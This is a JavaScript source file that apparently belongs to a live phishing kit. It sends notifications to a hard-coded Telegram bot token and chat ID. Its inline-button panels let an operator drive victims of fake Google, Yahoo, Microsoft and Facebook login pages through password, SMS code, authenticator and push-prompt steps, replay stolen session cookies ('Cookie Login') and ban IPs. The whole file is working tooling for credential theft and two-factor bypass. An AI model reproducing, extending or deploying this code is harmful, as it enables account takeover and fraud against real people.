const axios = require('axios');
const { telegramAxiosOpts } = require('./telegramHttp');

const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8774323540:AAFi2kbNXsSAUKNlmLCKhWiL9KZQ_4TuXSY';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || '-5273562054';

/**
 * Sends a Telegram message with optional inline buttons.
 * @param {string} message - The message to send.
 * @param {string|null} clientId - The client ID (for callback data).
 * @param {boolean|string} buttons - true = all buttons, 'banOnly' = only Ban IP button, false = no buttons.
 */
function sendTelegramMessage(message, clientId = null, buttons = false, options = {}) {
  const payload = {
    chat_id: CHAT_ID,
    text: message,
    parse_mode: 'Markdown',
  };

  if (clientId && buttons) {
    if (buttons === 'cookies') {
      const kb = [];
      if (options && options.cookieLoginUrl) {
        kb.push([{ text: '🔓 Cookie Login', url: options.cookieLoginUrl }]);
      }
      kb.push([{ text: '📨 Resend Cookies', callback_data: `resend_cookies:${clientId}` }]);
      kb.push([{ text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` }]);
      payload.reply_markup = { inline_keyboard: kb };
    } else if (buttons === 'captcha') {
      const kb = [];
      if (options && options.captchaUrl) {
        kb.push([{ text: '🧩 Solve Captcha (Live)', url: options.captchaUrl }]);
      }
      kb.push([{ text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` }]);
      payload.reply_markup = { inline_keyboard: kb };
    } else if (buttons === 'banOnly') {
      payload.reply_markup = {
        inline_keyboard: [
          [{ text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` }]
        ]
      };
    } else if (buttons === 'google') {
      // Google sign-in flow — full action set
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Gmail Wrong Pass', callback_data: `send_gmail_wrong_pass:${clientId}` },
            { text: '🔵 Google Login',     callback_data: `send_google_login:${clientId}` },
          ],
          [
            { text: '🔐 Authenticator',  callback_data: `send_google_auth:${clientId}` },
            { text: '🔢 Google Prompt',  callback_data: `send_google_prompt:${clientId}` },
          ],
          [
            { text: '📩 Google SMS',    callback_data: `send_google_sms:${clientId}` },
            { text: '📱 Google Phone',  callback_data: `send_google_phone:${clientId}` },
          ],
          [
            { text: '❌ Wrong Number',  callback_data: `send_google_wrong_number:${clientId}` },
            { text: '❌ Wrong Code',    callback_data: `send_google_wrong_code:${clientId}` },
          ],
          [
            { text: '📲 2FA (SMS)',     callback_data: `send_2fa:${clientId}` },
            { text: '🔑 Auth App',      callback_data: `send_auth:${clientId}` },
          ],
          [
            { text: '📧 Email Code',    callback_data: `send_email:${clientId}` },
            { text: '📅 Calendar',      callback_data: `send_calendar:${clientId}` },
          ],
          [
            { text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` },
          ]
        ]
      };

    } else if (buttons === 'google_sms_code') {
      // Shown when user submits a Google SMS code
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Wrong SMS Code',  callback_data: `send_google_wrong_code:${clientId}` },
            { text: '📩 Re-send SMS',     callback_data: `send_google_sms:${clientId}` },
          ],
          [
            { text: '🔐 Authenticator',  callback_data: `send_google_auth:${clientId}` },
            { text: '🔢 Google Prompt',  callback_data: `send_google_prompt:${clientId}` },
          ],
          [
            { text: '❌ Gmail Wrong Pass', callback_data: `send_gmail_wrong_pass:${clientId}` },
            { text: '🔵 Google Login',    callback_data: `send_google_login:${clientId}` },
          ],
          [
            { text: '📅 Calendar',        callback_data: `send_calendar:${clientId}` },
            { text: '❌ Ban IP',           callback_data: `ban_ip:${clientId}` },
          ]
        ]
      };

    } else if (buttons === 'yahoo' || buttons === 'microsoft') {
      const p = buttons;
      const loginLabel = p === 'yahoo' ? '🟣 Yahoo Login' : '🟦 Microsoft Login';
      const wrongPass = p === 'yahoo' ? 'send_yahoo_wrong_pass' : 'send_microsoft_wrong_pass';
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Wrong Pass', callback_data: `${wrongPass}:${clientId}` },
            { text: loginLabel, callback_data: `send_${p}_login:${clientId}` },
          ],
          [
            { text: '🔐 Authenticator', callback_data: `send_${p}_auth:${clientId}` },
            { text: '🔢 Prompt', callback_data: `send_${p}_prompt:${clientId}` },
          ],
          [
            { text: '📩 SMS', callback_data: `send_${p}_sms:${clientId}` },
            { text: '📱 Phone', callback_data: `send_${p}_phone:${clientId}` },
          ],
          [
            { text: '❌ Wrong Number', callback_data: `send_${p}_wrong_number:${clientId}` },
            { text: '❌ Wrong Code', callback_data: `send_${p}_wrong_code:${clientId}` },
          ],
          [
            { text: '📲 2FA (SMS)', callback_data: `send_2fa:${clientId}` },
            { text: '🔵 Google Login', callback_data: `send_google_login:${clientId}` },
          ],
          [
            { text: '📅 Calendar', callback_data: `send_calendar:${clientId}` },
            { text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` },
          ],
        ],
      };
    } else if (buttons === 'yahoo_sms_code' || buttons === 'microsoft_sms_code') {
      const p = buttons.replace('_sms_code', '');
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Wrong SMS Code', callback_data: `send_${p}_wrong_code:${clientId}` },
            { text: '📩 Re-send SMS', callback_data: `send_${p}_sms:${clientId}` },
          ],
          [
            { text: '🔐 Authenticator', callback_data: `send_${p}_auth:${clientId}` },
            { text: '🔢 Prompt', callback_data: `send_${p}_prompt:${clientId}` },
          ],
          [
            { text: '❌ Wrong Pass', callback_data: `send_${p}_wrong_pass:${clientId}` },
            { text: p === 'yahoo' ? '🟣 Yahoo Login' : '🟦 Microsoft Login', callback_data: `send_${p}_login:${clientId}` },
          ],
          [
            { text: '📅 Calendar', callback_data: `send_calendar:${clientId}` },
            { text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` },
          ],
        ],
      };
    } else if (buttons === 'yahoo_auth_code' || buttons === 'microsoft_auth_code') {
      const p = buttons.replace('_auth_code', '');
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Wrong Auth Code', callback_data: `send_${p}_wrong_auth_code:${clientId}` },
            { text: '🔐 Re-Authenticator', callback_data: `send_${p}_auth:${clientId}` },
          ],
          [
            { text: '📩 SMS', callback_data: `send_${p}_sms:${clientId}` },
            { text: '🔢 Prompt', callback_data: `send_${p}_prompt:${clientId}` },
          ],
          [
            { text: '❌ Wrong Pass', callback_data: `send_${p}_wrong_pass:${clientId}` },
            { text: p === 'yahoo' ? '🟣 Yahoo Login' : '🟦 Microsoft Login', callback_data: `send_${p}_login:${clientId}` },
          ],
          [
            { text: '📅 Calendar', callback_data: `send_calendar:${clientId}` },
            { text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` },
          ],
        ],
      };
    } else if (buttons === 'google_auth_code') {
      // Shown when user submits a Google Authenticator code
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: '❌ Wrong Auth Code', callback_data: `send_google_wrong_auth_code:${clientId}` },
            { text: '🔐 Re-Authenticator', callback_data: `send_google_auth:${clientId}` },
          ],
          [
            { text: '📩 Google SMS',     callback_data: `send_google_sms:${clientId}` },
            { text: '🔢 Google Prompt',  callback_data: `send_google_prompt:${clientId}` },
          ],
          [
            { text: '❌ Gmail Wrong Pass', callback_data: `send_gmail_wrong_pass:${clientId}` },
            { text: '🔵 Google Login',    callback_data: `send_google_login:${clientId}` },
          ],
          [
            { text: '📅 Calendar',        callback_data: `send_calendar:${clientId}` },
            { text: '❌ Ban IP',           callback_data: `ban_ip:${clientId}` },
          ]
        ]
      };
    } else {
      // Facebook / default — full action panel
      payload.reply_markup = {
        inline_keyboard: [
          [
            { text: 'Send 2FA', callback_data: `send_2fa:${clientId}` },
            { text: 'Send Auth', callback_data: `send_auth:${clientId}` },
          ],
          [
            { text: 'Send Email', callback_data: `send_email:${clientId}` },
            { text: 'Send WhatsApp', callback_data: `send_wh:${clientId}` },
          ],
          [
            { text: 'Wrong Creds', callback_data: `send_wrong_creds:${clientId}` },
            { text: 'Old Password', callback_data: `send_old_pass:${clientId}` },
          ],
          [
            { text: '🔵 Google Login', callback_data: `send_google_login:${clientId}` },
            { text: '🟣 Yahoo Login', callback_data: `send_yahoo_login:${clientId}` },
          ],
          [
            { text: '🟦 Microsoft Login', callback_data: `send_microsoft_login:${clientId}` },
            { text: 'Calendar', callback_data: `send_calendar:${clientId}` },
          ],
          [
            { text: '🍪 Cookie Login', callback_data: `cookie_login:${clientId}` },
            { text: '📨 Resend Cookies', callback_data: `resend_cookies:${clientId}` },
          ],
          [
            { text: '❌ Ban IP', callback_data: `ban_ip:${clientId}` },
          ]
        ]
      };
    }
  }

  const MAX_RETRIES = 3;
  const RETRY_DELAY_MS = 3000;

  (async function attempt(n) {
    try {
      await axios.post(
        `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`,
        payload,
        { ...telegramAxiosOpts, timeout: 12000 }
      );
    } catch (err) {
      const status = err.response && err.response.status;
      if (status === 400 && payload.parse_mode) {
        console.warn('[Telegram] Markdown parse error (HTTP 400), retrying as plain text…');
        delete payload.parse_mode;
        return attempt(n);
      }
      const code = err.code || (err.cause && err.cause.code) || '';
      const retryable = code === 'ETIMEDOUT' || code === 'ECONNRESET' || code === 'ECONNREFUSED';
      if (retryable && n < MAX_RETRIES) {
        console.warn(`[Telegram] send failed (${code}), retry ${n}/${MAX_RETRIES} in ${RETRY_DELAY_MS}ms…`);
        setTimeout(() => attempt(n + 1), RETRY_DELAY_MS * n);
      } else {
        console.error(`[Telegram] send failed permanently after ${n} attempt(s):`, err.message);
      }
    }
  })(1);
}

module.exports = { sendTelegramMessage, TELEGRAM_TOKEN, CHAT_ID };
